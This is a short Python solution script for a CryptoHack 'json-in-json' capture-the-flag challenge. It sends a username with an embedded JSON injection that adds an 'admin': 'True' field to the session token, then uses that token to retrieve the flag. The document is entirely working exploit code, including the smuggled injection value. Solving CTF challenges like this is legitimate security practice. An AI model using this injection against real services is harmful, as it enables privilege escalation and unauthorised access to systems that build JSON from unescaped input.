import requests

CHALLENGE = 'https://web.cryptohack.org/json-in-json'
username = 'admin", "admin": "True'
encoded = requests.get(f'{CHALLENGE}/create_session/{username}/').json()['session']
FLAG = requests.get(f'{CHALLENGE}/authorise/{encoded}/').json()['response'].split()[-1]
print('Here is the flag:', FLAG)
